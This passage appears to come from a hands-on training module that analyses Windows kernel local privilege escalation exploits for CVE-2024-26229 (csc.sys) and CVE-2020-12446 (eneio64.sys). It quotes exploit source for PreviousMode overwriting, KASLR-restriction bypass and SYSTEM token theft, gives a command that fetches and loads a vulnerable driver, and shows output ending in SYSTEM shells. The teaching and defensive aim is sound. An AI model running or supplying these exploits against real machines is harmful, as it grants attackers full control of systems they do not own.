Authentication ID:         (0,3e7)
Impersonation Level:       Anonymous
TokenType:                 Primary
Source: *SYSTEM*           TokenFlags: 0x2800 ( Token in use )
Token ID: e3184895         ParentToken ID: 0
Modified ID:               (0, bb7e4)        <------
<SNIP>
```

Both tokens represent the SYSTEM account and expose the same set of privileges and both of them share the `same value of "Modified ID"`, i.e. `(0, bb7e4)`, which is an LUID that changes each time the token is modified. The fact that both processes share the same “Modified ID” value is a strong indicator that a token duplication likely occurred. 

`ModifiedId` is a value of type [`LUID`](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-luid) that is part of the `nt!_TOKEN` structure.

```shell
lkd> dt nt!_TOKEN ffffb78640edc9f0 ModifiedId.LowPart
nt!_TOKEN
   +0x038 ModifiedId         : 
      +0x000 LowPart            : 0xbb7e4
```

The following WinDbg command can be used to enumerate processes that share a token with the same `ModifiedId`. Here, we find the `cmd.exe` and `powershell.exe` processes, which were created from a process that duplicated the token of `winlogon.exe`, which is also listed.

```shell
lkd> dx -g @$cursession.Processes.Select(p => new { procName = (char[15])p.KernelObject.ImageFileName, procKrnlObj = p.KernelObject}).Where(t => ((nt!_TOKEN*)(t.procKrnlObj.Token.Object & ~0xF))->ModifiedId.LowPart == 0xbb7e4)
=======================================================
=             = (+) procName        = (+) procKrnlObj =
=======================================================
= [0x23c]     - "winlogon.exe"      - {...}           =
= [0x1f64]    - "cmd.exe"           - {...}           =
= [0x2084]    - "conhost.exe"       - {...}           =
= [0x1628]    - "cmd.exe"           - {...}           =
= [0x1bc8]    - "conhost.exe"       - {...}           =
= [0x25b4]    - "powershell.exe"    - {...}           =
=======================================================
```


CVE-2024-26229 LPE Kernel Exploit Analysis - T1404
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, connect to the target IP via RDP using the provided credentials. Most of the actions and commands covered from this point until the end of this section can be replicated directly on the target system, providing a more comprehensive understanding of the presented topics.</p>
    </div>
</div>

<u>Within the test VM, the compiled sample program and tools can be found at the following path:</u>

* **ntoskrnl.exe.i64**: `C:\Users\Administrator\Desktop\DLLs\ntoskrnl.exe.i64`
* **csc.sys.i64**: `C:\Users\Administrator\Desktop\CVE-2024-26229\csc.sys.i64`
* **CVE-2024-26229.exe**: `C:\Users\Administrator\Desktop\CVE-2024-26229>CVE-2024-26229.exe`

---

Recently, the [CVE-2024-26229](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2024-26229) vulnerability in the Windows Client-Side Caching (CSC) service was actively exploited using publicly available proof-of-concept code, despite being patched by Microsoft on April 9th, 2024.

Windows Client-Side Caching allows access to remote share files by creating local copies under `C:\Windows\CSC`. The Offline Files feature can be enabled via Control Panel → Sync Center → Manage offline files.

![Windows Sync Center (Control Panel) showing Offline Files status “Ready for first sync,” with File Explorer open to network share dc01 and a context menu on dc-share with “Always available offline” selected.](images/module-334-050.png)<br>

### Exploit Code Analysis

The [following exploit code](https://github.com/RalfHacker/CVE-2024-26229-exploit/blob/main/exploit.c) demonstrates how CVE-2024-26229 is abused. The core logic resides in the `Exploit` function. It first initializes a CSC device object attribute structure using `InitializeObjectAttributes`, then passes it to `NtCreateFile` to obtain a handle to the CSC driver.

```cpp
// <SNIP>

NTSTATUS Exploit()
{
	UNICODE_STRING  objectName = { 0 };
	OBJECT_ATTRIBUTES objectAttr = { 0 };
	IO_STATUS_BLOCK iosb = { 0 };
	HANDLE handle;
	NTSTATUS status = 0;

	uintptr_t Sysproc = 0;
	uintptr_t Curproc = 0;
	uintptr_t Curthread = 0;
	uintptr_t Token = 0;

	HANDLE hCurproc = 0;
	HANDLE hThread = 0;
	uint32_t Ret = 0;
	uint8_t mode = UserMode;

	pRtlInitUnicodeString(&objectName, L"\\Device\\Mup\\;Csc\\.\\.");
	InitializeObjectAttributes(&objectAttr, &objectName, 0, NULL, NULL);

	status = pNtCreateFile(&handle, SYNCHRONIZE, &objectAttr, &iosb, NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_OPEN_IF, FILE_CREATE_TREE_CONNECTION, NULL, 0);
	if (!NT_SUCCESS(status))
	{
		printf("[-] NtCreateFile failed with status = %x\n", status);
		return status;
	}

// <SNIP>
```

The exploit then uses `GetObjPtr` to retrieve the SYSTEM `EPROCESS` kernel address, as well as the current process `KTHREAD` and `EPROCESS` kernel addresses. `EPROCESS` and `KTHREAD` represent process and thread objects in kernel space. To resolve these addresses, `GetObjPtr` walks the system handle table obtained via `NtQuerySystemInformation` and matches process IDs and handle values to locate the corresponding kernel objects.

```cpp
// <SNIP>


    // Leak the SYSTEM EPROCESS object kernel address

	Ret = GetObjPtr(&Sysproc, 4, 4);
	if (Ret != NULL)
	{
		return Ret;
	}
	printf("[+] System EPROCESS address = %llx\n", Sysproc);


    // Leak the current KTHREAD object kernel address 

	hThread = OpenThread(THREAD_QUERY_INFORMATION, TRUE, GetCurrentThreadId());
	if (hThread != NULL)
	{
		Ret = GetObjPtr(&Curthread, GetCurrentProcessId(), hThread);
		if (Ret != NULL)
		{
			return Ret;
		}
		printf("[+] Current THREAD address = %llx\n", Curthread);
	}

    // Leak the current EPROCESS object kernel address

	hCurproc = OpenProcess(PROCESS_QUERY_INFORMATION, TRUE, GetCurrentProcessId());
	if (hCurproc != NULL)
	{
		Ret = GetObjPtr(&Curproc, GetCurrentProcessId(), hCurproc);
		if (Ret != NULL)
		{
			return Ret;
		}
		printf("[+] Current EPROCESS address = %llx\n", Curproc);
	}

// <SNIP>
```
<!-- 
![image](images/module-334-051.png)<br> -->

The vulnerability is triggered when `NtFsControlFile` is invoked with the `CSC_DEV_FCB_XXX_CONTROL_FILE` control code and an `InputBuffer` set to `CurrentThread + KTHREAD_PREVIOUS_MODE_OFFSET − 0x18`. This request is handled by the vulnerable CSC routine `CscDevFcbXXXControlFile`.

```cpp
	status = pNtFsControlFile(handle, NULL, NULL, NULL, &iosb, CSC_DEV_FCB_XXX_CONTROL_FILE, /*Vuln arg*/ (void*)(Curthread + KTHREAD_PREVIOUS_MODE_OFFSET - 0x18), 0, NULL, 0);
	if (!NT_SUCCESS(status))
	{
		printf("[-] NtFsControlFile failed with status = %x\n", status);
		return status;
	}
```


When `CscDevFcbXXXControlFile` processes the control code, it takes the supplied `InputBuffer` pointer, adds an offset of `0x18`, and writes a zero to the resulting address. Because the input pointer is not validated, the exploit can write a zero to an arbitrary address in user or kernel space, as the driver is associated with Client-Side Caching, i.e., [csc.sys](https://www.file.net/process/csc.sys.html), executes in kernel mode.

```cpp
__int64 __fastcall CscDevFcbXXXControlFile(__int64 a1)
{
    // <SNIP>

    CscUpdateAndCaptureConnectionStateEx(*(_QWORD *)(a1 + 0x38), v2, a1, 0, (__int64)&v13, 1);
    if ( (v13 & 0x10) != 0 )
    {
      if ( *(_BYTE *)(a1 + 0x20) == 0xD && !*(_BYTE *)(a1 + 0x230) )
      {
        if ( *(_DWORD *)(a1 + 0x20C) == 0x1401A3 )
        {
          pInputBuffer = *(_QWORD *)(a1 + 0x218);
          v4 = 0;
          *(_QWORD *)(a1 + 0xB8) = 0; 
          *(_QWORD *)(pInputBuffer + 0x18) = 0;  <<------
        }
        else if ( *(_DWORD *)(a1 + 0x20C) == 0x1401AC && *(_DWORD *)(a1 + 0x228) >= 0x24u )
        {
          v8 = *(_DWORD *)(*(_QWORD *)(a1 + 0x218) + 8LL);
          if ( v8 != 2 )
            v7 = (unsigned __int8)-(v8 != 0);
          v4 = RxFinalizeConnection(*(PNET_ROOT *)(*(_QWORD *)(v2 + 0x28) + 0x20LL), *(PV_NET_ROOT *)(v2 + 0x28), v7);

    // <SNIP>

```

When a user-mode application invokes an `Nt*` or `Zw*` system call, the system call handler transitions the thread to kernel mode and sets the [PreviousMode](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/previousmode) field (`ETHREAD+0x232`) to `UserMode`. Kernel routines rely on this field to determine whether parameters **originate from user mode (`PreviousMode` = 0) or kernel mode (`PreviousMode` = 1)**.

For example, `MiReadWriteVirtualMemory`, which underlies `NtReadVirtualMemory` and `NtWriteVirtualMemory`, checks the `PreviousMode` field. If the value is `UserMode`, the routine validates that `BaseAddress` and `Buffer` reference user-mode memory and not a kernel-mode memory address. If the value is `KernelMode`, these checks are completely bypassed, and the caller is allowed to write in kernel-mode memory:

```cpp
__int64 __fastcall MiReadWriteVirtualMemory(
    __int64 ProcessHandle,
    unsigned __int64 BaseAddress,
    unsigned __int64 Buffer,
    __int64 BufferSize,
    unsigned __int64 NumberOfBytesRead,
    unsigned int DesiredAccess)
{

// <SNIP>

    v9 = 0LL;
    v27[0] = 0LL;
    CurrentThread = KeGetCurrentThread();
    PreviousMode = CurrentThread->PreviousMode;
    v25 = PreviousMode;
    if (PreviousMode)  // If PreviousMode = user caller => perform address sanity checks
    {
        if (BufferSize + BaseAddress < BaseAddress
         || BufferSize + BaseAddress > 0x7FFFFFFF0000LL
         || Buffer + BufferSize < Buffer
         || Buffer + BufferSize > 0x7FFFFFFF0000LL)
        {
            return 0xC0000005LL;
        }
    }

    // <SNIP>
}
```

This behavior explains why the exploit targets `KTHREAD_PREVIOUS_MODE_OFFSET − 0x18`: the vulnerable CSC routine `overwrites` the caller’s `PreviousMode` field with `KernelMode` (`0`).

```cpp
    // <SNIP>

	status = pNtFsControlFile(handle, NULL, NULL, NULL, &iosb, CSC_DEV_FCB_XXX_CONTROL_FILE, /*Vuln arg*/ (void*)(Curthread + KTHREAD_PREVIOUS_MODE_OFFSET - 0x18), 0, NULL, 0);
	if (!NT_SUCCESS(status))
	{
		printf("[-] NtFsControlFile failed with status = %x\n", status);
		return status;
	}

    // <SNIP>
```

Finally, the exploit invokes [Write64](https://github.com/RalfHacker/CVE-2024-26229-exploit/blob/5efa298b0379259729ee107d3448a2304fa45ad8/exploit.c#L138), a wrapper around `NtWriteVirtualMemory`, to replace the current process access token pointer with the SYSTEM process token pointer. It then restores `PreviousMode` to `UserMode`. This results in the current process `being elevated to SYSTEM`.

```cpp
    // <SNIP>

	Write64(Curproc + EPROCESS_TOKEN_OFFSET, Sysproc + EPROCESS_TOKEN_OFFSET, 0x8);

	Write64(Curthread + KTHREAD_PREVIOUS_MODE_OFFSET, &mode, 0x1);

	system("cmd.exe");

    // <SNIP>
```

This makes it possible to trigger a privilege escalation by executing the `CVE-2024-26229.exe` exploit, resulting in a highly privileged `cmd.exe` process:

```shell
C:\Users\Administrator\Desktop\CVE-2024-26229>CVE-2024-26229.exe
[+] System EPROCESS address = ffff808379e9b080
[+] Current THREAD address = ffff80837d899080
[+] Current EPROCESS address = ffff80837f5e6080
[!] Leveraging DKOM to achieve LPE
[!] Calling Write64 wrapper to overwrite current EPROCESS->Token
Microsoft Windows [Version 10.0.20348.587]
(c) Microsoft Corporation. All rights reserved.

C:\Users\Administrator\Desktop\CVE-2024-26229>whoami
nt authority\system
```


# CVE-2020-12446 LPE Kernel Exploit Analysis - T1404
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **eneio64.sys**: `C:\Users\Administrator\Downloads\eneio64.sys`
- **CVE-2020-12446.exe**: `C:\Users\jake\Desktop\CVE-2020-12446.exe`
- **CVE-2020-12446-sedebug.exe**: `C:\Users\Administrator\Desktop\CVE-2020-12446-sedebug..exe`
- **ntoskrnl.exe.i64**: `C:\Users\Administrator\Desktop\ntoskrnl\ntoskrnl.exe.i64`
- **EtwExplorer**: `C:\Users\Administrator\Desktop\EtwExplorer.v0.3\EtwExplorer\EtwExplorer.exe`
---

In the previous section, we analyzed a practical case of a vulnerable driver that allowed write access to kernel virtual memory. This enabled us to elevate system privileges by replacing the exploit token with the token of the `SYSTEM` process. However, the vulnerable driver `csc.sys` only allowed writes to kernel virtual memory. A vulnerable driver can also expose a different type of access, which is access to the system’s physical memory. In this section, we will see how such drivers can be exploited for local privilege escalation.

Here, we will face a new challenge. Our exploit is designed to run on Windows Server 2025 version 24H2. Starting with Windows 11 24H2, it is no longer possible to use [NtQuerySystemInformation](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntquerysysteminformation) as we did previously to retrieve the address of the Handle Table. The `NtQuerySystemInformation` routine has been hardened in the kernel and now requires the caller to hold the `SeDebugPrivilege` privilege before it can leak a kernel address. We will cover this in more detail later.

### Target Vulnerable Driver: eneio64.sys

The driver we will exploit here is `eneio64.sys` from [Trident Z Lighting Control v1.00.08](https://www.touslesdrivers.com/index.php?v_page=23&v_code=62196&v_langue=en), an application used to control the lighting of [RGB RAM modules](https://www.gskill.com/products/1/165/166/Trident-Z-RGB). It is a signed driver whose certificate had not been revoked at the time this module was written. This driver exposes a vulnerable IOCTL that allows read and write access to an `arbitrary amount of physical memory`.

Whether it is used to control the lighting of RAM modules or other hardware, RGB lighting drivers often require very low-level access to function. The LED controllers on RGB RAM and motherboards communicate over the `SMBus/I2C` bus, which Windows does not normally expose to standard software. Many systems lock down this bus through BIOS or ACPI for security reasons, which means regular APIs cannot access it. To send lighting commands, these drivers run in kernel mode and access physical memory regions associated with the SMBus/I2C controller or chipset registers, bypassing these restrictions so they can communicate directly with the hardware. This is necessary because Windows does not provide a standard user-mode interface for SMBus/I2C control, so the driver must interact with the hardware at a low level to manage the LEDs.

The particularity of this driver is that, although it is listed in the [loldrivers.io](https://www.loldrivers.io/drivers/90ecbbf7-b02f-424d-8b7d-56cc9e3b5873/) database, which contains a collection of vulnerable drivers, it is not present in the [Microsoft Vulnerable Drivers Blocklist](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/design/microsoft-recommended-driver-block-rules). If that were the case, the operating system would refuse to load this driver into the kernel.

The `eneio64.sys` driver can be downloaded and started as a service using PowerShell as follows. Note that the target machine does not have an internet connection; the command is provided for illustrative purposes.

```powershell
PS C:\> Invoke-WebRequest -Uri "https://github.com/magicsword-io/LOLDrivers/raw/main/drivers/66066d9852bc65988fb4777f0ff3fbb4.bin" -OutFile "C:\Users\Administrator\Downloads\eneio64.sys"; sc.exe create eneio64 binPath=C:\Users\Administrator\Downloads\eneio64.sys type=kernel; sc.exe start eneio64
```

The service behind this driver is already installed on the machine provided in this section. You only need to start it using `sc.exe`.

```shell
C:\> sc.exe start eneio64

SERVICE_NAME: eneio64
        TYPE               : 1  KERNEL_DRIVER
        STATE              : 4  RUNNING
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
        PID                : 0
        FLAGS              :

C:\> driverquery /v | findstr /I eneio64

eneio64      eneio64                eneio64                Kernel        Manual     Running    OK         TRUE        FALSE        0                 8,192       0          9/9/2014 11:36:29 PM   \??\C:\Users\Administrator\Downloads\eneio64.sys 4,096
```
---
## Exploit Analysis

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that the complete exploit's source code is shown at the end of this section.
</p>
    </div>
</div>

The `eneio64.sys` driver exposes an IOCTL that allows a program to obtain a view of a defined number of bytes of physical memory starting from physical address `0x0`. A more detailed analysis of this vulnerability is [available here](https://xacone.github.io/eneio-driver.html#:~:text=Vulnerability%20Overview%3A%20Read/Write%20Access%20to%20Physical%20Memory). 

The vulnerable IOCTL, which is `0x80102040`, is defined by the constant `IOCTL_WINIO_MAPPHYSTOLIN`. In the `Exploit` function, the exploit starts by asking the driver to provide a view of 8 GB of physical memory through [DeviceIoControl](https://learn.microsoft.com/en-us/windows/win32/api/ioapiset/nf-ioapiset-deviceiocontrol) using this IOCTL. Any size can be specified here because the driver does not verify whether the installed physical memory is smaller than the requested size. The driver will then map a view of the requested amount of physical memory into the address space of the process that issued the IOCTL.

```cpp
UINT64 Exploit(HANDLE drv) {

    DWORD self_pid = GetCurrentProcessId();
    printf("[*] Current process PID: %lu\n", self_pid);

    HMODULE hModule = LoadLibrary(L"ntoskrnl.exe");
    printf("[*] ntoskrnl.exe loaded at 0x%llx\n", hModule);

    INPUTBUF* inbuf = (INPUTBUF*)malloc(sizeof(INPUTBUF));
    inbuf->Size = 0x200000000;
    inbuf->val2 = 0;
    inbuf->val3 = 0;
    inbuf->MappingAddress = 0;
    inbuf->val5 = 0;

    DWORD bytes_returned;
    BOOL success = DeviceIoControl(
        drv,
        IOCTL_WINIO_MAPPHYSTOLIN,
        inbuf,
        sizeof(INPUTBUF),
        inbuf,
        sizeof(INPUTBUF),
        &bytes_returned,
        (LPOVERLAPPED)NULL
    );

// <SNIP>
```

Now that our exploit has a view over the required amount of physical memory, the next step is to locate the different kernel objects in order to steal the token of the `System` process and obtain `NT AUTHORITY\SYSTEM` privileges. However, we are on a 24H2 version of Windows, and unlike previous versions, it is no longer possible to retrieve the kernel runtime address using [EnumDeviceDrivers](https://learn.microsoft.com/en-us/windows/win32/api/psapi/nf-psapi-enumdevicedrivers) or the Handle Table address using [NtQuerySystemInformation](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntquerysysteminformation). These limitations are known as the [24H2 KASLR leak restrictions](https://windows-internals.com/kaslr-leaks-restriction/).

### Circumvention of Leak Restrictions
#### Extraction of Kernel's PML4E

To overcome these restrictions, the exploit uses another method: locating the low stub. The low stub is a small, undocumented structure that resides somewhere within the first megabyte of the system’s physical memory layout, meaning at an address between `0x0` and `0x100000`. The low stub is a structure of type [PROCESSOR_START_BLOCK](https://github.com/mic101/windows/blob/6c4cf038dbb2969b1851511271e2c9d137f211a9/WRK-v1.2/base/ntos/inc/amd64.h#L3333-L3410).


```cpp
typedef struct _PROCESSOR_START_BLOCK {

    FAR_JMP_16 Jmp;
    ULONG CompletionFlag;
    PSEUDO_DESCRIPTOR_32 Gdt32;
    PSEUDO_DESCRIPTOR_32 Idt32;
    KGDTENTRY64 Gdt[PSB_GDT32_MAX + 1];
    ULONG64 TiledCr3;
    FAR_TARGET_32 PmTarget;
    FAR_TARGET_32 LmIdentityTarget;
    PVOID LmTarget;
    PPROCESSOR_START_BLOCK SelfMap;
    ULONG64 MsrPat;
    ULONG64 MsrEFER;
    KPROCESSOR_STATE ProcessorState;

} PROCESSOR_START_BLOCK;
```


This structure is mapped at the virtual address `nt!HalpLowStub`. At offset `+0x90`, there is a nested structure of type `KPROCESSOR_STATE`, which contains the value of the `CR3` register. `CR3` holds the physical address of the top-level page table, called the PML4 (Page Map Level 4).

```shell
lkd> dt _KPROCESSOR_STATE poi(nt!HalpLowStub)+0x90
nt!_KPROCESSOR_STATE
   +0x000 SpecialRegisters : _KSPECIAL_REGISTERS
   +0x0f0 ContextFrame     : _CONTEXT

lkd> dt _KPROCESSOR_STATE poi(nt!HalpLowStub)+0x90 SpecialRegisters.Cr3
nt!_KPROCESSOR_STATE
   +0x000 SpecialRegisters     : 
      +0x010 Cr3                  : 0x1ae000
```

When the CPU needs to translate a virtual address to a physical address, it starts by reading the value inside `CR3` to find the `PML4` table. Each process has its own PML4 table, so when Windows switches to a different process, it changes the value in CR3 to point to that process’s PML4 table. This is how each process gets its own separate virtual memory space.

On 64-bit Windows, virtual memory uses four-level paging. The `CR3` register points to the base of the PML4 table. Each PML4 entry (PML4E) points to a PDPT (Page Directory Pointer Table). Each PDPT entry (PDPTE) points to a PD (Page Directory). Each PD entry (PDE) points to a PT (Page Table), and each PTE (Page Table Entry) in the PT finally maps to a 4 KB physical page. More information is available in [this blog post](https://connormcgarr.github.io/paging/) that explains in detail how paging works on Windows.


The value of `CR3` here is actually the one used by the `System` process, meaning the kernel. It allows us to access the kernel paging tables and therefore obtain a view of kernel memory. We will use this `CR3` value to translate a virtual address into a physical address. The `VirtualToPhysical` function is responsible for converting a virtual address into the corresponding physical address so that we can later read from or write to it. This same physical address is also referenced by `nt!HalpLowStubPhysicalAddress`.

```shell
lkd> ? poi(nt!HalpLowStub)
Evaluate expression: -8946416828416 = fffff7e6`8000c000

lkd> !vtop 0x1ae000 fffff7e68000c000
Amd64VtoP: Virt fffff7e68000c000, pagedir 00000000001ae000
Amd64VtoP: PML4E 00000000001aef78
Amd64VtoP: PDPE 0000000000277cd0
Amd64VtoP: PDE 0000000000003000
Amd64VtoP: PTE 0000000000004060
Amd64VtoP: Mapped phys 0000000000013000
Virtual address fffff7e68000c000 translates to physical address 13000.

lkd> ? poi(HalpLowStubPhysicalAddress)
Evaluate expression: 77824 = 00000000`00013000
```

#### Extraction of Kernel's Entry Point

Another interesting value we can extract from the low stub is the `Windows kernel runtime entry point`, contained in `KPROCESSOR_STATE.SpecialRegisters.Rip`.

```shell
lkd> dt _KPROCESSOR_STATE poi(nt!HalpLowStub)+0x90 ContextFrame.Rip
nt!_KPROCESSOR_STATE
   +0x0f0 ContextFrame     : 
      +0x0f8 Rip              : 0xfffff800`8913b3a0

lkd> u 0xfffff800`8913b3a0 L1
nt!KiSystemStartup:
fffff800`8913b3a0 4883ec38        sub     rsp,38h
```

Since `ntoskrnl.exe` is a PE-format file, we can retrieve its entry point RVA from its image:

```shell
lkd> dt _IMAGE_DOS_HEADER fffff800`88600000 e_lfanew
nt!_IMAGE_DOS_HEADER
   +0x03c e_lfanew : 0n304

lkd> dt _IMAGE_NT_HEADERS64 fffff800`88600000+0n304 OptionalHeader.AddressOfEntryPoint
nt!_IMAGE_NT_HEADERS64
   +0x018 OptionalHeader                     : 
      +0x010 AddressOfEntryPoint                : 0xb3b3a0
```

This gives us the last 3 bytes of the kernel entry point. To locate the low stub, we therefore scan the first megabyte of physical memory (`0x0` to `0x100000`) through our read access and search for an address that ends with these same three bytes, which correspond to the runtime address of the kernel entry point. Once it is found, subtracting the entry point offset from this address yields the base address of the kernel. This allows the exploit to recover the kernel address without using [EnumDeviceDrivers](https://learn.microsoft.com/en-us/windows/win32/api/psapi/nf-psapi-enumdevicedrivers).


```cpp
// <SNIP>

if (success) {
    wprintf(L"[*] Mapped 0x%llx bytes at 0x%p\n", inbuf->Size, inbuf->MappingAddress);
    BYTE* memory_data = (BYTE*)inbuf->MappingAddress;

    DWORD_PTR ntosEntryPoint = GetModuleEntryPoint(hModule);
    printf("[*] NTOSKRNL.exe entry point at 0x%llx\n", ntosEntryPoint);

    UINT64 KeCapPersThOffset = ((UINT64)GetProcAddress(hModule, "KeCapturePersistentThreadState") - (UINT64)hModule);
    printf("[*] KeCapturePersistentThreadState offset is 0x%llx\n", KeCapPersThOffset);

    UINT64 supposedNtosBase = 0;
    ULONG32 cr3 = 0;

    for (DWORD_PTR physical_offset = 0; physical_offset < 0x100000; physical_offset += sizeof(UINT64)) {
        UINT64 qword_value = ReadMemoryU64(memory_data, physical_offset);
        if ((qword_value & 0xFFFFF) == (ntosEntryPoint & 0xFFFFF)) {
            printf("[*] Found KiSystemStartup in LowStub: 0x%p\n", (void*)qword_value);
            supposedNtosBase = (qword_value - ntosEntryPoint);
            printf("[*] From KiSystemStartup, we can assume NTOS base address is 0x%p\n", (void*)supposedNtosBase);

            ULONG32 cr3_physical = physical_offset - 0xf8 - 0xf0 + 0x010;
            cr3 = ReadMemoryU64(memory_data, cr3_physical);
            printf("[*] CR3 (PML4E) = %llx\n", cr3);
            break;
        }
    }

// <SNIP>
```

#### Process Objects Address Retrieval

The exploit now has the kernel base address, but it still needs to retrieve the addresses of the `EPROCESS` objects without using `NtQuerySystemInformation`. There is a kernel-exported routine called `KeCapturePersistentThreadState`. This routine uses the global variable `PsActiveProcessHead`, which is a pointer to the head of the doubly linked list that contains all processes in the system.

```shell
lkd> u nt!KeCapturePersistentThreadState+0xfa L3

nt!KeCapturePersistentThreadState+0xfa:
fffff801`932aa1fa 488d056facc400  lea     rax,[nt!PsLoadedModuleList (fffff801`93ef4e70)]
fffff801`932aa201 48894320        mov     qword ptr [rbx+20h],rax
fffff801`932aa205 488d05c4b2c500  lea     rax,[nt!PsActiveProcessHead (fffff801`93f054d0)]    <----
```

As a reminder, this list can be traversed in WinDbg using the `FromListEntry` LINQ function.

```shell
lkd> dx @$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")
@$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")                
    [0x0]            [Type: _EPROCESS]
    [0x1]            [Type: _EPROCESS]
    [0x2]            [Type: _EPROCESS]
    [0x3]            [Type: _EPROCESS]
    [...]

lkd> dx -g @$processList.Select(p => new { ProcObjAddr = &p, ProcName = (char[15])p.ImageFileName})
===========================================================
=           = (+) ProcObjAddr       = (+) ProcName        =
===========================================================
= [0x0]     - 0xffff8b07c468e040    - "System"            =
= [0x1]     - 0xffff8b07c4720080    - "Registry"          =
= [0x2]     - 0xffff8b07c7537040    - "smss.exe"          =
= [0x3]     - 0xffff8b07c74f3480    - "csrss.exe"         =
= [0x4]     - 0xffff8b07c7a3e140    - "wininit.exe"       =
= [0x5]     - 0xffff8b07c7a42080    - "csrss.exe"         =
= [0x6]     - 0xffff8b07c7a1e080    - "winlogon.exe"      =
= [0x7]     - 0xffff8b07c7adf080    - "services.exe"      =
= [0x8]     - 0xffff8b07c7aec4c0    - "WerFault.exe"      =
= [0x9]     - 0xffff8b07c7a43080    - "lsass.exe"         =
= [0xa]     - 0xffff8b07c7bc0080    - "svchost.exe"       =
= [0xb]     - 0xffff8b07c7c18140    - "fontdrvhost.ex"    =
= [0xc]     - 0xffff8b07c7c1a140    - "fontdrvhost.ex"    =
<SNIP>
```

Since it is exported by `ntoskrnl.exe`, the offset of this routine can be obtained using `GetProcAddress`. This offset is then added to the kernel base address to obtain the runtime address of `KeCapturePersistentThreadState`. The exploit then only has to walk through this function to compute the address of `PsActiveProcessHead`.


```cpp
// <SNIP>

     UINT64 KeCapPersThOffset = ((UINT64)GetProcAddress(hModule, "KeCapturePersistentThreadState") - (UINT64)hModule);
     printf("[*] KeCapturePersistentThreadState offset is 0x%llx\n", KeCapPersThOffset);

        // <SNIP>

        ULONG64 KeCapPersThAddr = KeCapPersThOffset + supposedNtosBase;
        printf("[*] nt!KeCapturePersistentThreadState is at 0x%p\n", (void*)KeCapPersThAddr);

        ULONG64 KeCapPersThAddrPhysical = VirtualToPhysical(cr3, KeCapPersThAddr, memory_data);
        printf("[*] nt!KeCapturePersistentThreadState physical address at 0x%p\n", (void*)KeCapPersThAddrPhysical);

        ULONG64 PsActiveProcessHead = 0;
        int occ = 0;

        for (int i = 0; i < 1000; i++) {
            if (i >= 2 &&
                memory_data[KeCapPersThAddrPhysical + i - 2] == 0x48 &&
                memory_data[KeCapPersThAddrPhysical + i - 1] == 0x8D &&
                memory_data[KeCapPersThAddrPhysical + i] == 0x05) {
                occ++;
                int seq_offset = i - 2;

                if (occ == 2) {
                    INT32 rip_offset = *(INT32*)&memory_data[KeCapPersThAddrPhysical + seq_offset + 3];
                    UINT64 instruction_addr = KeCapPersThAddr + seq_offset;
                    UINT64 rip_next = instruction_addr + 7;
                    UINT64 target_addr = rip_next + rip_offset;
                    PsActiveProcessHead = target_addr;
                    break;
                }
            }
        }

// <SNIP>
```

#### SYSTEM Token Theft


The exploit will then use `PsActiveProcessHead` to traverse the doubly linked list and will:
1. Locate the `System` process, whose PID is `4`, and retrieve its token.
2. Locate the exploit process using its PID and assign it the token of the `System` process.


```cpp
// <SNIP>

    if (pid == 4) {
        ULONG64 system_eprocess_pa = VirtualToPhysical(cr3, eprocess_va, memory_data);
        printf("[*] System.exe EPROCESS Physical Address at %llx\n", system_eprocess_pa);

        pSystemTokenVa = ReadMemoryU64(memory_data, (UINT64)(system_eprocess_pa + TOKEN_OFFSET));
        pSystemTokenVa &= ~0xF;
        printf("[*] System.exe Token virtual address is 0x%llx\n", pSystemTokenVa);
    }

    if (pid == self_pid) {
        ULONG64 pExploitTokenPa = 0x0;
        found_self = true;
        printf("[*] Found self (exploit.exe) at EPROCESS: 0x%llx\n", eprocess_va);

        ULONG64 exploit_eprocess_pa = VirtualToPhysical(cr3, eprocess_va, memory_data);
        pExploitTokenPa = (UINT64)(exploit_eprocess_pa + TOKEN_OFFSET);
        printf("[*] Current process EPROCESS Token Physical Address at %llx\n", pExploitTokenPa);
        printf("[*] System.exe Token virtual address is 0x%llx\n", pSystemTokenVa);

        for (int i = 0; i < sizeof(UINT64); ++i) {
            memory_data[pExploitTokenPa + i] = (BYTE)((pSystemTokenVa >> (i * 8)) & 0xFF);
        }

        printf("[*] Token switched!\n");
        break;
    }

// <SNIP>
```

Running the exploit (`CVE-2020-12446.exe`) from user `jake` triggers the creation of a PowerShell process running in the `NT AUTHORITY\SYSTEM` context.

```shell
C:\Users\jake\Desktop>CVE-2020-12446.exe
[*] Successfully opened the device handle
[*] Current process PID: 9952
[*] ntoskrnl.exe loaded at 0x7ff6b80f0000
[*] Mapped 0x200000000 bytes at 0x000002A494590000
[*] NTOSKRNL.exe entry point at 0xb3b3a0
[*] KeCapturePersistentThreadState offset is 0x2aa100
[*] Found KiSystemStartup in LowStub: 0xFFFFF804AA33B3A0
[*] From KiSystemStartup, we can assume NTOS base address is 0xFFFFF804A9800000
[*] CR3 (PML4E) = 1ae000
[*] nt!KeCapturePersistentThreadState is at 0xFFFFF804A9AAA100
[*] nt!KeCapturePersistentThreadState physical address at 0x00000001004AA100
[*] Walking PsActiveProcessHead...
[*] System.exe EPROCESS Physical Address at 1096a3040
